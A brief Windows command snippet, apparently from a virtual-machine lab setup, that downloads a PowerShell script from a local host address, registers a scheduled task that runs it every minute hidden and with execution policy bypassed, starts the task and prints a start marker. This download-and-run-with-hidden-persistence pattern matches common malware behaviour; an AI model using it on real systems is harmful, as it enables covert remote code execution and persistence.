curl.exe -s -o C:\Users\alt\EXP\agent\piworker.ps1 http://10.0.2.2:8080/serve/agent/piworker.ps1
schtasks /create /f /tn PIWork /sc minute /mo 1 /tr "powershell -nop -ep bypass -w hidden -file C:\Users\alt\EXP\agent\piworker.ps1" | Out-Null
schtasks /run /tn PIWork
"PIWORK-STARTED " + (Get-Date -Format s)
